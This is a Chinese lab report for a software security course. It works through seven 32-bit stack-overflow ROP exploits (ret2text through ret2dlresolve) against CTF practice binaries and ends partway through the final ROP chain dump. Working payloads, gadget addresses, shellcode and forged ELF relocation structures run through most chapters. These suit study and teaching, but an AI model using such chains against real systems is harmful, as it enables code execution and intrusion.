# 实验 2A 实验报告：基于栈溢出的 ROP 利用

> 《软件与系统安全》实验 2A　俞乐楠　202628013229090\
> 日期：2026-11-30\
> 代码仓库：https://github.com/Vel044/ex2a-rop\
> 代码与脚本：`exploits/`、`scripts/`；运行日志：`evidence/`；演示视频：`俞乐楠_202628013229090_ex2A_play.mp4`

---

---

## 0. 摘要

本实验在 32 位 x86 Linux 上复现了 6 个由易到难的栈溢出 ROP 利用：

1. **ret2text**：直接跳进程内已有的 `system("/bin/sh")` 代码；
2. **ret2shellcode**：跳到自己写到可执行内存里的 shellcode；
3. **ret2syscall**：手拼 `pop` gadget + `int 0x80` 完成 `execve("/bin/sh", 0, 0)`；
4. **ret2libc1**：跳 `system@plt`，手工伪造 cdecl 参数帧；
5. **ret2libc2**：二进制里没有 `"/bin/sh"`，先用 `gets` 把字符串写进 bss，再 `system(buf2)`；
6. **ret2libc3**：连 `system` 都没有，用 `puts@plt` 泄露 `__libc_start_main@got`，算 libc 基址后二次 ROP。

在此之上完成 CTF-Wiki **高级 ROP** 选做题一道：**ret2dlresolve（2015 XDCTF pwn200, partial RELRO）**。
它不依赖任何 libc 泄露，而是在可写的 bss 里伪造 `Elf32_Rel / Elf32_Sym / 字符串表`，
利用 `PLT0` 把"重定位请求"交给动态链接器，让 `_dl_runtime_resolve` 把 `system` 解析出来并直接调用。

7 道题全部拿到 shell。

---

---

## 1. 实验环境

| 项目 | 值 |
| --- | --- |
| 宿主 | macOS 26（Apple Silicon M4） |
| 实验机 | Docker Desktop，`ubuntu:22.04`，`--platform linux/amd64` |
| 内核 | 6.12.54-linuxkit（aarch64；32 位 ELF 由 qemu 转译运行） |
| libc | glibc 2.35（Ubuntu 22.04 i386） |
| 工具 | gcc-multilib、gdb（+ gdb-multiarch）、pwntools 4.13.1、ROPgadget 7.7、patchelf、binutils |

---

32 位进程的地址空间由内核用 `mm_struct` / `vm_area_struct` 组织，代码、数据、共享库各占一段。
本实验的七道题，攻击的都只是其中两段：**代码段**（现成的 `system`、`gets`、`int 0x80`）与**数据段**（bss）。

![Linux 进程虚拟内存的组织方式：`task_struct → mm_struct → vm_area_struct` 描述每一段虚拟内存（来源：课件 P6）](figures/lecture-p06-memlayout.png)


---

```{=latex}
\newpage
```

## 2. ret2text：第一次栈溢出

### 2.1 题干

讲义发下来的是 `challenges/ret2text/` 这个目录，里面只有一个源码、一个编译好的程序、一个 5 行的脚本：

| 文件 | 是什么 | 拿它干什么 |
| --- | --- | --- |
| `ret2text.c` | 495 字节的 C 源码 | 看漏洞在哪、程序里已经有什么现成的东西 |
| `ret2text` | 10 KB 的 32 位 ELF | 真正要打的程序 |
| `exploit.py` | 讲义给的 5 行脚本 | 只需要填两个数：偏移、目标地址 |

源码原文：

```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("/bin/sh");
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("There is something amazing here, do you know anything?\n");
    gets(buf);
    printf("Maybe I will tell you next time !");

    return 0;
}
```

先看它是个什么程序：

```
$ file challenges/ret2text/ret2text
challenges/ret2text/ret2text: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=4f13f004f23ea39d28ca91f2bb83110b4b73713f, with debug_info, not stripped
$ pwn checksec challenges/ret2text/ret2text
[*] '/work/challenges/ret2text/ret2text'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
    Debuginfo:  Yes
```

讲义给的脚本：

```python
#!/usr/bin/env python
from pwn import *

sh = process('./ret2text')
target = 0x804863a
sh.sendline('A' * (0x6c + 4) + p32(target))
sh.interactive()
```

**这道题其实只有两个数要确定**：`0x6c + 4`（垃圾要填多长）和 `0x804863a`（返回地址改成什么）。

### 2.2 目的：让它执行 `secure()` 里那条 `system("/bin/sh")`

源码里本来就有一条能开 shell 的语句：

```c
void secure(void) {
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if (input == secretcode)      // ← 随机数，正常输入永远猜不中
        system("/bin/sh");
}
```

`secretcode` 是 `rand()` 出来的，靠输入猜中不现实。但我们**根本不需要进入 `secure()`**——
只要跳到那条 `system` 调用上就行，它编译出来是：

```asm
 804863a: movl   $0x8048763,(%esp)   ; 0x8048763 = "/bin/sh"
 8048641: call   8048490 <system@plt>
```

于是目标变成一句话：**把 `main` 的返回地址改成 `0x0804863a`**，`main` 一执行 `ret` 就落到这两条指令上，
`system("/bin/sh")` 直接被调起来。（`0x8048763` 是字符串地址，`objdump -d` 或 `strings -tx` 都能查到。）

### 2.3 它为什么能被打：`gets` 与栈帧

`main` 里唯一的漏洞是 `gets(buf)`：它不检查长度，一直写到换行为止，`buf` 之后压着的东西会被全部盖掉。
"能盖多少"取决于 `buf` 在栈上的位置，所以先要把栈帧搞清楚：

- 参数从右向左压栈，`call` 压入返回地址，`ret` 弹出返回地址；
- 被调函数的序言是 `push ebp; mov ebp, esp; sub esp, N`，尾声是 `leave; ret`（等价 `mov esp, ebp; pop ebp; ret`）；
- 参数放在**栈**上而不是寄存器里，这是 32 位 cdecl 与 RISC 的最大区别，也正是后面能"伪造栈帧"的前提。

![x86 函数调用约定：caller 压参、`call` 等价于 `push 返回地址; jmp`，callee 的序言/尾声就是上面三条指令（来源：课件 P15）](figures/lecture-p15-calling.png)

以 `ret2text` 的 `main` 为例，只需要看懂三条指令：

```asm
08048648 <main>:
 8048648: push   %ebp
 8048649: mov    %esp,%ebp
 804864b: and    $0xfffffff0,%esp     ; ① 16 字节对齐
 804864e: add    $0xffffff80,%esp     ; ② 给本函数留 0x80 字节
 ...
 80486a7: lea    0x1c(%esp),%eax     ; ③ eax = &buf = esp + 0x1c，只算地址，esp 不变
 80486ab: mov    %eax,(%esp)         ; 把 &buf 写到栈顶那个参数槽，esp 也不变
 80486ae: call   8048460 <gets@plt>  ; 这时才压返回地址：esp -= 4
```

注意这两条指令**都不移动栈指针**：`lea` 只写 `eax`，`mov %eax,(%esp)` 只写内存。
整段 `main` 里真正改动 `esp` 的只有 `push ebp`、`and`、`add`/`sub esp`、`call` 和 `leave`。

**① `and $0xfffffff0,%esp`：16 字节对齐**

`gcc` 在调用函数前要求 `esp` 是 16 的倍数（SSE 指令的要求）。这条把 `esp` 的低 4 位清零、向下取整，
可能吃掉 0/4/8/12 字节——`buf` 和 `ebp` 之间那段"空隙"就是这么来的。

**② `add $0xffffff80,%esp`：留 0x80 字节**

`0xFFFFFF80` 就是 `-0x80` 的补码（`0xFFFFFF80 + 0x80 = 0x100000000`，截断成 32 位是 0），
所以这条等价于 `sub esp, 0x80`。为什么正好 0x80：

- **16 字节**：出参区，`setvbuf` 的 4 个参数就写在这里（`movl $2,0x8(%esp)` 那几条）；
- **100 字节**：`char buf[100]`；
- **12 字节**：填充。栈帧大小要是 16 的倍数，`16 + 100 = 116` 凑到 `128`，多出的 12 字节不放东西，只为对齐；
- 合计 `0x10 + 0xc + 0x64 = 0x80`。

**③ `lea 0x1c(%esp),%eax`：`buf` 的起点**

`0x1c` = 16（出参区）+ 12（填充），所以 `buf = esp + 0x1c`。

于是 `buf` 写满 100 字节后，还要再越过对齐空隙和保存的 `ebp`，才够到返回地址：

```
buf → ebp      = 0x64（buf）+ 0x8（对齐空隙）= 0x6c
buf → 返回地址 = 0x6c + 4 = 0x70 = 112
```

对齐空隙并不固定：进入 `main` 时 `esp` 的对齐不同，它就可能是 0/4/8/12，偏移随之变化。
ret2libc3 第二次进 `main` 时就是 0x68（见第 7 章）。

实测：`scripts/gdb32.sh` 把 qemu 的 gdbstub 和 gdb 连起来，只有十几行：

```bash
#!/usr/bin/env bash
# 用 qemu-i386-static 的 gdbstub 调试 32 位目标（Apple Silicon 的 Docker 里 ptrace 用不了）
# 用法:
#   ./scripts/gdb32.sh challenges/ret2text/ret2text
#   ./scripts/gdb32.sh challenges/ret2text/ret2text -ex "b *0x80486ae" -ex c -ex "p/x \$ebp" -ex "x/wx \$esp"
set -euo pipefail
cd "$(dirname "$0")/.."
BIN="${1:?用法: gdb32.sh <bin> [gdb -ex ...]}"
shift || true
PORT="${PORT:-1234}"
qemu-i386-static -g "$PORT" "$BIN" >/dev/null 2>&1 &
QPID=$!
trap 'kill "$QPID" 2>/dev/null || true' EXIT
sleep 0.5
gdb-multiarch -q "$BIN" -ex "set architecture i386" -ex "target remote localhost:$PORT" "$@"
```

断在 `call gets` 上量一次：

```bash
$ ./scripts/gdb32.sh challenges/ret2text/ret2text \
      -ex "b *0x80486ae" -ex "c" -ex "p/x \$ebp" -ex "x/wx \$esp" \
      -ex "p/x \$ebp - *(unsigned int*)\$esp"
Breakpoint 1, 0x080486ae in main ()
$1 = 0x408006e8                     ; ebp
0x40800660:     0x4080067c          ; [esp] 里存的是 buf 的地址
$2 = 0x6c                           ; ebp - buf = 0x6c
```

`0x80486ae` 是反汇编里 `call gets@plt` 那条指令的代码段地址；断在这里读出 `ebp` 和 `buf`，
相减即 `ebp - buf = 0x6c`，再加 4 字节就是返回地址的偏移 `0x70`。

### 2.4 动手前先看防护：为什么不能写 shellcode

| 机制 | 含义 | 对本题的影响 |
| --- | --- | --- |
| NX / DEP | 数据页不可执行 | 栈上 shellcode 失效 → 只能 ROP；ret2shellcode 是例外（见第 3 章） |
| Canary | 返回地址前插 cookie，返回前校验 | 本实验所有题都没开，否则要先泄露 canary |
| PIE | 代码段基址随机 | 全都没开，地址写死即可 |
| RELRO | 重定位表 / GOT 只读 | 全部 Partial RELRO → `.got.plt` 可写，第 8 章的 ret2dlresolve 依赖它 |
| ASLR | 栈、libc、堆基址随机 | 栈地址不能猜（ret2shellcode 因此不用栈），libc 要先泄露（ret2libc3） |

`checksec` 只能看 ELF 头里的标记（比如 `GNU_STACK`），**不代表运行时页权限真的如此**，
这一点在 ret2shellcode 一章踩了坑。

> "既然数据段不能执行，那我去代码段找一些指令片段，拼凑出我要的逻辑。"

每段 gadget 以 `ret` 结尾，`ret` 从栈上"自动"取出下一段地址，于是栈变成了指令序列（ROP chain）。
32 位下参数通过栈传递，所以"找 gadget"主要找 `pop reg; ret` 这种能把栈上的值装进寄存器的片段。

---

所以后面每道题的"打法"其实都是同一句话的变体：**先看防护挡住了什么，再决定跳到哪、要不要先泄露、要不要先写数据。**

### 2.5 我干了啥：112 字节垃圾 + 一个地址

**利用**：直接把 `main` 的返回地址改成 `0x0804863a`。这里有一个细节：我们跳进去时 `esp`
正好指向"返回地址之后"的 payload 数据，`movl $0x8048763,(%esp)` 只是把指针写到 `[esp]`，
随后的 `call` 会把返回地址压栈，于是 `system` 看到的 `[esp+4]` 正是这个指针 —— 参数天然对齐，
**不需要额外的假返回地址**（这一点与第 5 章的 ret2libc1 不同）。

![ret2text 的覆盖方案：前 0x70 字节（0x6c 垃圾 + 4 字节 ebp）填满后，下一个 4 字节就落在 main() 的返回地址上（来源：课件 P22）](figures/lecture-p22-ret2text.png)

```python
payload = flat(b"A" * 0x70, p32(0x0804863a))
sh = process("./challenges/ret2text/ret2text")
sh.sendlineafter(b"do you know anything?", payload)
sh.interactive()
```

**结果**：`id` → `uid=0(root)`，`evidence/verify_all.log` 中标记 `__PWNED_RET2TEXT__`。

### 2.6 复盘：这道题教会我们什么

- **劫持 `ret` 就是劫持 `eip`**：栈上的返回地址是一个普通数据槽，溢出能改它，程序就会"跳"过去；
- **参数天然对齐**：这条 `movl $0x8048763,(%esp); call system` 是现成的调用序列，`call` 会自己把返回地址压栈，
  所以 `system` 看到的 `[esp+4]` 正好是 `"/bin/sh"`，不需要额外的占位返回地址；
- **不进入函数、只复用指令**：`secure()` 里的 `scanf`、`rand` 一行都没执行，我们只借用了中间 4 条指令，
  这就是"面向返回编程"最朴素的样子。

后面六道题要补的"零件"依次是：**可执行的 shellcode**（ret2shellcode）、**系统调用的所有参数**（ret2syscall）、
**一个假返回地址**（ret2libc1）、**字符串从哪来**（ret2libc2）、**libc 基址是多少**（ret2libc3）、
**连符号都没有时怎么让链接器帮忙**（ret2dlresolve）。


---

---

## 3. ret2shellcode：让数据段变得可执行

**保护**：Partial RELRO / No canary / **NX 关闭**（`GNU_STACK = RWE`，即用 `-z execstack` 编译）/ No PIE。

**漏洞**：

```c
char buf2[100];                  // 全局数组 → .bss，0x0804a080
int main(void) {
    char buf[100];
    gets(buf);                   // 溢出
    strncpy(buf2, buf, 100);     // 恰好把 buf 前 100 字节拷进 buf2
}
```

`strncpy` 等于给攻击者提供了一个"把数据搬到指定可写地址"的原语，而 `buf2` 就在 bss。
思路：payload 开头放 shellcode（长度 44 字节 < 100，`strncpy` 会把它一起搬过去），
中间填满到 0x70，最后把返回地址改成 `0x0804a080`。

![ret2shellcode 的覆盖方案：payload 开头放 shellcode，`strncpy` 把它搬进 bss 的 buf2，返回地址改指 buf2（来源：课件 P28）](figures/lecture-p28-shellcode.png)

**踩到的坑：`.bss` 到底能不能执行？**

`checksec` 显示 `NX disabled`，但那是根据 `PT_GNU_STACK = RWE` 判断的；
而 `buf2` 位于数据段的 `PT_LOAD`，实际权限是 `RW`：

```
LOAD  0x000000 0x08048000 R E     ; 代码
LOAD  0x000f08 0x08049f08 RW      ; 数据 ← buf2 在这里
GNU_STACK                    RWE  ; 栈可执行
```

原题能在旧环境复现，是因为 **32 位进程 + 可执行栈**会触发内核的
`READ_IMPLIES_EXEC` 人格：所有"可读"页都变成可执行，`.bss` 因此能跑 shellcode。
本实验里 32 位 ELF 由 qemu 转译运行，这条人格不生效：`checksec` 说 `NX disabled`、`GNU_STACK` 确实是 `RWE`，但把返回地址指向
`buf2` 后仍然在 `0x0804a080` 处 SIGSEGV —— 因为**栈可执行 ≠ 数据段可执行**。

因此我写了 `scripts/make_data_exec.py`：**只**把数据段 `PT_LOAD` 的 `p_flags` 从 `RW` 补成 `RWX`，
把当年的内存权限还原，漏洞与 payload 完全不变：

```
PT_LOAD[3] vaddr=0x8049f08 memsz=0x1dc: 0x6 -> 0x7 (RW -> RWX)
```

（`evidence/` 记录了原版与补丁版的对比；原版 SIGSEGV，补丁版拿到 shell。）

```python
shellcode = asm(shellcraft.sh())                 # 44 字节
payload = shellcode.ljust(0x70, b"A") + p32(0x0804a080)
```

**结果**：`__PWNED_RET2SHELLCODE__` + `uid=0(root)`。

**思考**：`strncpy(buf2, buf, 100)` 这种"程序自己提供写原语"的巧合在现实中很少见，
但它正是 `memcpy`/`strcpy` 类漏洞的典型价值：**写原语可以把数据放到任何可写地址**，
而目标地址只需要可写，不必可执行 —— 第 6 章的 ret2libc2 里我用同样的原语（`gets`）写 `"/bin/sh"`。


---

## 4. ret2syscall：自己拼一次系统调用

**保护**：NX enabled，**静态链接**（`rop` 里带完整 libc），没有 `system`，但数据段有 `"/bin/sh"`。

x86-32 系统调用走 `int 0x80`，`eax = 系统调用号`，参数依次在 `ebx, ecx, edx, esi, edi, ebp`。
`execve` 是 11 号，`execve("/bin/sh", NULL, NULL)` 需要：

```
eax = 0x0b    ebx = &"/bin/sh"    ecx = 0    edx = 0    然后 int 0x80
```

课件里给的过程很直观——先在 `.rodata` 里 `grep` 到 `"/bin/sh"`，再用 `ROPgadget` 过滤出需要的 `pop` 与 `int 0x80`：

![课件里定位要素的过程：`.rodata` 中找 `"/bin/sh"`，再用 ROPgadget 过滤 pop / int（来源：课件 P35）](figures/lecture-p35-syscall.png)

**gadget 搜索**：

```
$ ROPgadget --binary rop --only "pop|ret" | grep -E "pop eax ; ret$|pop ecx ; pop ebx ; ret$|pop edx ; ret$"
0x080bb196 : pop eax ; ret
0x0806eb91 : pop ecx ; pop ebx ; ret
0x0806eb6a : pop edx ; ret
$ ROPgadget --binary rop --only "int" | grep "int 0x80"
0x08049421 : int 0x80
$ grep -abo "/bin/sh" rop
484360:/bin/sh              # 文件偏移 0x76408 → 虚拟地址 0x080be408
```

**payload**：

![ret2syscall 的 ROP 链：先用 gadget 把 eax/ebx/ecx/edx 摆好，再 `int 0x80` 触发 execve](figures/fig-ret2syscall.png)

链路执行时 `esp` 依次"吃掉"这些值，等价于把寄存器摆好后执行一次系统调用。
注意 `int 0x80` 后面不需要额外地址：`execve` 成功就不返回，失败才会继续 `ret`。

**结果**：`__PWNED_RET2SYSCALL__` + `uid=0(root)`。

**思考**：ret2syscall 说明"没有 `system` 也能拿 shell"，代价是要自己准备调用约定与参数。
如果连 `"/bin/sh"` 也没有，就得自己写字符串（如 ret2libc2 用 `gets`，或者用 ROP 把 `/bin/sh`
写进 bss），这就是 ret2libc2 与 ret2syscall 的组合思路。


---

## 5. ret2libc1：手工伪造 system 的栈帧

**保护**：NX enabled；`secure()` 里有 `system("shell!?")`（参数不对），`rodata` 里有 `"/bin/sh"`。

```asm
08048460 <system@plt>:          ; PLT 表项，地址固定
 8048460: jmp *0x804a018
...
08048720: "/bin/sh"             ; rodata
```

**cdecl 视角**：`system` 不知道自己是被 `call` 进来的还是被 `ret` 进来的，它只按 cdecl 读
`[esp+4]`。所以用 `ret` 进入 `system` 时，栈必须摆成下面这样：`[esp]` 是 `system` 的返回地址
（随便填），`[esp+4]` 才是参数。

![ret2libc1 的覆盖方案：返回地址处放 system 地址，紧跟一个占位返回地址，再跟参数指针；system 只按 cdecl 读 [esp+4]（来源：课件 P46）](figures/lecture-p46-libc1.png)

```python
payload = flat(b"A"*0x70, p32(0x08048460), p32(0xcccccccc), p32(0x08048720))
```

**结果**：`__PWNED_RET2LIBC1__`。

**思考**：ret2text跳的是 `secure` 中间那条 `mov [esp], 参数; call system`，
参数自己会摆好；而这里跳的是 `system` 本体，**必须自己补一个假返回地址**，
否则 `[esp]` 会被 `system` 当成返回地址、`[esp+4]` 就错位了。这两题的差别是理解 cdecl 的最好练习。


---

## 6. ret2libc2：先用 gets 写字符串

**保护**：NX enabled；有 `system@plt`，**所有段里都没有 `"/bin/sh"`**；bss 里有个 `buf2`。

要素缺一个：需要一个"可读可写"的位置放字符串（不需要可执行，因为不在那里执行代码）。
正好程序里有 `gets@plt`，可以让它把 `"/bin/sh"` 读进 `buf2`。问题是：`gets` 也是真函数，
它读完后 `ret` 到下一个地址时，栈要恢复平衡 ——`gets` 只吃一个参数，而链上的布局要求
`gets` 的参数位置和 `system` 的参数位置复用同一个地址，因此中间垫一个 `pop ebx; ret`：

```asm
0x0804843d : pop ebx ; ret        ; 弹出 gets 的参数，顺便把 esp 抬 4
```

**payload（第一次输入）**：

![ret2libc2 的覆盖方案：gets → pop ebx; ret → system；中间的 pop 吃掉 gets 的参数，顺便让 esp 停在 system 的参数位置（来源：课件 P53）](figures/lecture-p53-libc2.png)

执行流：`main` 返回 → `gets(buf2)`（等第二次输入）→ `pop ebx`（吃掉 buf2）→ `ret` 到 `system`
→ 此时 `[esp+4]` 还是 `buf2` → `system("/bin/sh")`。

**payload（第二次输入）**：`b"/bin/sh"`。

**结果**：`__PWNED_RET2LIBC2__`。

**思考**：这是"手动 call"的典型：想让 ROP 链连调两个 libc 函数，必须同时照顾
"参数怎么传"和"栈怎么平"。讲义给了两种排版（方案 1 用 `gets` + `pop`，方案 2 直接
`gets(s)` 后接 `system(buff2)`），本质都是让 `esp` 停在正确的位置。


---

## 7. ret2libc3：泄露 libc 基址再打第二轮

**保护**：NX enabled；没有 `system`，没有 `"/bin/sh"`，只有 `gets` 溢出。

**泄露思路**：`puts(addr)` 会把 `addr` 指向的内存当字符串输出，直到 `\0`。
所以让 `puts@plt` 去打印 `__libc_start_main@got` 的内容，就得到了该函数在运行时的真实地址；
libc 是 PIE 共享库（页对齐基址 + 固定偏移），减去已知偏移即得基址：

```
libc_base = leak - offset(__libc_start_main)
system    = libc_base + offset(system)
binsh     = libc_base + offset("/bin/sh")
```

本环境（glibc 2.35 i386）偏移：

```
__libc_start_main = 0x21560
system            = 0x48180
"/bin/sh"         = 0x1bd0d5
```

**第一步 payload**：

```
'A'*0x70 | puts@plt | main | __libc_start_main@got
           ^ret       ^puts返回地址  ^puts参数
```

注意第三个字段必须是"返回地址"，即 `main`，这样 `puts` 打完泄露值后会**重新回到 main**，
程序可以再溢出一次（讲义称之为"两次劫持"）。

![ret2libc3 第一阶段：puts 打印 __libc_start_main@got 的内容，返回地址指向 main 以便二次溢出（来源：课件 P67）](figures/lecture-p67-libc3.png)

```
泄露输出示例：leak = 0x40863560 → libc_base = 0x40842000
```

**关键细节：第二次进入 main 的偏移是 0x68，不是 0x70。**

`main` 第一次是 `__libc_start_main` 用 `call` 进来的，进入时 `esp % 16 = 0xc`（`ebp & 0xf = 8`）。
第二次是我们 `ret` 进去的：此时 `esp` 正好落在"payload 中 `main` 字段之后 4 字节"的位置，
`esp % 16 = 0`，`push ebp` 后 `ebp & 0xf = 0`，于是

```
buf → 返回地址 = (ebp & 0xf) + 0x68 = 0x68
```

用 0x70 会错位 8 字节（覆盖到保存的 ebp 后半段），表现为 `system` 里崩溃。
这也是讲义原题 `exploit.py` 里第一阶段用 112、第二阶段用 104 的原因。

**第二步 payload**：

```
'A'*0x68 | system | 0xdeadbeef | binsh
```

**结果**：`__PWNED_RET2LIBC3__`，日志里同时打印了 leak 与 libc base。

**思考**：

- 用 `__libc_start_main` 是因为它在 `main` 之前一定被解析（GOT 里已是真实地址），
  不需要担心"函数还没调用过、GOT 里是 PLT 桩"的问题；
- 但它的偏移依赖 libc 版本，真实题目里会用 `LibcSearcher` / `DynELF` 或直接拿到目标机的 `libc.so`；
  本题我用的就是"跑程序的那一份 libc"（`/lib/i386-linux-gnu/libc.so.6`），所以偏移一定对。
- 若题目给了 `libc.so` 但运行环境版本不同，正确做法是 `patchelf --set-interpreter` 配对应 ld-linux
  再用该 libc 跑，否则"泄露是对的、偏移是错的"，失败非常隐蔽。

---


---

## 8. 高级 ROP 选做：ret2dlresolve（2015 XDCTF pwn200）

- 来源：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/>
- 题目：2015 XDCTF pwn200，32 位，**Partial RELRO**
- 目标：`challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32`

### 8.0 选题说明：高级 ROP 章里的三道题

ctf-wiki「高级 ROP」一章下有 **3 道**题：`ret2dlresolve/`、`ret2VDSO/`、`srop/`。
幻灯片给出的链接 `advanced-rop/advanced-rop/` 是这一章的绪论页，正文只有一句
"高级 ROP 其实和一般的 ROP 基本一样，其主要的区别在于它利用了一些更加底层的原理"，
题目要进三个子页才看得到。我对三道都做了可行性评估：

| 候选 | 成立条件 | 在本机（Apple Silicon + 容器）的评估结果 | 结论 |
| --- | --- | --- | --- |
| ret2dlresolve | Partial RELRO、一块可写内存、已知 `PLT0` / `JMPREL` | 三个条件全满足，实测拿到 shell | **采用** |
| SROP | 能触发 `rt_sigreturn`，且内核接受栈上伪造的 `SigreturnFrame` | Rosetta 不实现"按栈上帧恢复寄存器"；`qemu-x86_64` 直接触发 `rcu_read_unlock` 断言 | 无法复现 |
| ret2VDSO | 32 位 `[vdso]` 里有可用 gadget，且地址可预测或可泄露 | 本机 32 位进程由 qemu 转译运行，vDSO 的映射与内容无法按 Linux 原样确认 | 风险高于收益 |

最终选 ret2dlresolve：它不依赖任何特殊内核行为，全部计算在用户态完成，**可复现性最好**。
选题时"能不能稳定复现"比"看起来多难"更重要，这也是本实验记下的一条经验。

### 8.1 题目条件

```c
void vuln() {
    char buf[100];
    setbuf(stdin, buf);
    read(0, buf, 256);       // 100 字节缓冲区读 256 字节 → 溢出
}
int main() {
    char buf[100] = "Welcome to XDCTF2015~!\n";
    setbuf(stdout, buf);
    write(1, buf, strlen(buf));
    vuln();
    return 0;
}
```

- `buf` 在 `ebp - 0x6c`，`read` 长度 0x100，`buf → 返回地址` = `0x70`（112）；
- 二进制里**没有** `system`，**没有** `"/bin/sh"`；
- 但也**没有**可以泄露 libc 的 `puts/printf` 调用点（程序只调了 `write`）——
  也就是说第 7 章 ret2libc3 那套"先泄露再打"的路子在这里要费很大劲；
- Partial RELRO 意味着 `.got.plt` 可写、`.rel.plt` 只读，动态链接器仍然按"延迟绑定"工作。

这正是 **ret2dlresolve** 的用武之地：**不泄露、不需要 libc，让动态链接器自己把 `system` 解析出来。**

### 8.2 延迟绑定原理

第一次调用 libc 函数时，PLT 里的跳转目标是"桩"：

```asm
08048390 <read@plt>:
 8048390: jmp *0x804a010        ; GOT 里此时指向下一条指令（push 重定位下标）
 8048396: push $0x0             ; 重定位下标（REL 偏移）
 804839b: jmp 0x8048370          ; PLT0
08048370 <plt0>:
 8048370: push *0x804a004        ; link_map
 8048376: jmp *0x804a008         ; _dl_runtime_resolve
```

`_dl_runtime_resolve(link_map, reloc_index)` 会根据 `reloc_index` 去
`JMPREL(.rel.plt)` 找 `Elf32_Rel`，再顺着 `r_info` 找到 `Elf32_Sym`，再用 `st_name`
去 `STRTAB` 找符号名，`dlsym` 出来，**把结果写回 `r_offset` 指向的 GOT 槽，然后跳到它**。

![延迟绑定的完整路径：第一次调用时 GOT 里还是桩地址，解析完才写回真实地址](figures/fig-delay-binding.png)

关键点：**动态链接器并不检查这些结构是不是程序原始自带的**。
只要 `PLT0`、`GOT[1]`、`GOT[2]` 是真实的，`JMPREL` 里指向的那条"重定位"可以是我们伪造的。

### 8.3 伪造三件套

把下面三块结构写进可写的 bss（本题用 `read` 写进去）：

```c
typedef struct { Elf32_Addr r_offset; Elf32_Word r_info; } Elf32_Rel;
typedef struct { Elf32_Word st_name; Elf32_Addr st_value;
                 Elf32_Word st_size; unsigned char st_info, st_other;
                 Elf32_Half st_shndx; } Elf32_Sym;
```

- 伪造 `Elf32_Rel`：`r_offset` = 随便一个可写地址（解析结果会写到这里），
  `r_info` = `(sym_index << 8) | R_386_JMP_SLOT(7)`，其中 `sym_index` 指向我们的假 `Elf32_Sym`；
- 伪造 `Elf32_Sym`：`st_name` = 假 `Elf32_Sym` 到 "system" 字符串的相对偏移；
- 字符串表里放 `"system\0"`。

![伪造的三件套及其引用关系：`r_info` 指向假 `Elf32_Sym`，`st_name` 指向字符串 "system"](figures/fig-fake-reloc.png)

然后调用 `PLT0`，**重定位下标**要改成"假 `Elf32_Rel` 相对 `JMPREL` 的偏移"：

```
reloc_index = &fake_rel - JMPREL = 0x804ae00+disp - 0x8048324
```

`_dl_runtime_resolve` 拿到的就是我们的假重定位，解析 `system`，把地址写回 `r_offset`，
并 `jmp` 到 `system`；此时栈上的下一个字段就是 `system` 的参数 `"/bin/sh"`。

### 8.3.1 44 字节伪造结构的逐字段对照

pwntools 生成的 `dl.payload` 恰好 44 字节，被 `read` 写到 `0x804ae00`。逐字段拆开如下
（表中地址 = `0x804ae00` + 偏移）：

| 偏移 | 字节 | 字段 | 值 |
| --- | --- | --- | --- |
| `+0x00` | `73 79 73 74 65 6d 00 61` | 伪 strtab | `"system\0"` |
| `+0x08` | `63 61 61 61` | 填充 | `"caaa"`（链接器不读） |
| `+0x0c` | `94 2b 00 00` | `st_name` | `0x2b94` |
| `+0x10` | `00 00 00 00` | `st_value` | `0` |
| `+0x14` | `00 00 00 00` | `st_size` | `0` |
| `+0x18` | `00 00 00 00` | `st_info` / `st_other` / `st_shndx` | `0` / `0` / `0` |
| `+0x1c` | `00 ae 04 08` | `r_offset` | `0x0804ae00` |
| `+0x20` | `07 c4 02 00` | `r_info` | `0x0002c407` |
| `+0x24` | `2f 62 69 6e 2f 73 68 00` | 参数 | `"/bin/sh\0"` |

其中四个关键字段的来历：

- `st_name = 0x2b94`：`0x804ae00 − DT_STRTAB(0x804826c)`，是相对**真实** strtab 的偏移，
  恰好越界指到我们自己写的伪字符串；
- `sym_index = 0x2c4`：`(0x804ae0c − DT_SYMTAB(0x80481cc)) / 16`，即假 `Elf32_Sym` 的序号；
- `r_info = 0x0002c407`：`(sym_index << 8) \| 7`，低 8 位 `7` 是 `R_386_JMP_SLOT`，`ld.so` 会断言检查；
- `reloc_index = 0x2af8`：`0x804ae1c − DT_JMPREL(0x8048324)`，即假 `Elf32_Rel` 在重定位表里的"序号"。

最值得注意的就是 `st_name`：它本该是"`.dynstr` 内的偏移"，这里却给了一个**越界到 `.bss` 的值**，
而链接器不做范围检查，直接拿它当指针去读，于是读出了我们写的 `"system"`。
**"越界读 + 不校验"才是 ret2dlresolve 成立的根本原因**，而不是某个 gadget 挑得巧。

这三个数都可以脱离 pwntools 手算出来（容器内可直接跑）：

```bash
python3 - <<'EOF'
from pwn import *
elf = ELF("challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32")
strtab = elf.dynamic_value_by_tag("DT_STRTAB")   # 0x804826c
symtab = elf.dynamic_value_by_tag("DT_SYMTAB")   # 0x80481cc
jmprel = elf.dynamic_value_by_tag("DT_JMPREL")   # 0x8048324
d = 0x804ae00                                     # 伪造结构起始地址
print(hex(d - strtab), hex(((d + 0xc - symtab) // 16 << 8) | 7), hex(d + 0x1c - jmprel))
EOF
# 输出：0x2b94 0x2c407 0x2af8
```

### 8.4 用 pwntools 构造

本仓库 `exploits/ret2dlresolve.py` 的核心（pwntools 自动算地址与结构内容）：

```python
elf  = ELF(BIN)
rop  = ROP(elf)
dl   = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop.read(0, dl.data_addr, len(dl.payload))   # 1) 把伪造结构读进 bss
rop.ret2dlresolve(dl)                        # 2) PLT0 + 假重定位下标 + 参数
sh.sendline(flat({112: rop.chain(), 256: dl.payload}))
```

生成的链（`rop.dump()`）：

```
0x0000: 0x8048390 read(0, 0x804ae00, 44)
